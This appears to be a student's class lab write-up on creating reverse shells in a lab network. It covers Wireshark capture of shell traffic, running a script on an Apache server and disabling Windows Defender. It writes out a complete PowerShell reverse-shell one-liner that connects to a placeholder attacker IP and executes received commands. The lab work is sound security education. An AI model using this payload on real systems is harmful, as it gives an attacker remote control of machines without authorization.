# Class Activity Description
For this class activity, we focused on creating reverse shells in order to access systems on port 4449.
***
# Working Notes

To start off this lab, we did a simple wireshark packet reading against cyber.local creds. Below is a screenshot showing that we can read the inputs we put on the reverse shell. 

![image](https://github.com/user-attachments/assets/0a172d5f-b3a5-4141-bdc9-decfed8a5a2b)

Next we focused on the apache server, meaning we need to push a script to the server and then get it run but below is a picture of the script along with it running. Do note, I had to put bash in front of the it to make it run as seen in the second picture.

![image](https://github.com/user-attachments/assets/f4509af3-9823-4a61-bc74-269aa9a4a550)

![image](https://github.com/user-attachments/assets/3f7d99c2-2a33-4808-87bd-ac458b1bdf43)

Now comes the fun part as we now need to try and create a reverse shell for our Windows system! This requires two steps, with the first is disabling Window's Defender using the two commands found below.

![image](https://github.com/user-attachments/assets/8472a680-2e9a-4317-b3ca-ea11fa664f52)

Now that its disabled, we can run the script below and put a listener on our Kali system, giving us access!

```
powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 | Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```

![image](https://github.com/user-attachments/assets/0d920258-af8f-450e-9611-5343c17bd4d9)

Lastly we just need to create a script in order to create a reverse shell on our kali systems! This isn't hard as the simple php script below is all you need.

![image](https://github.com/user-attachments/assets/312d1dc9-723d-4b81-8ffb-6eb47c902ec7)



***
# Trouble shooting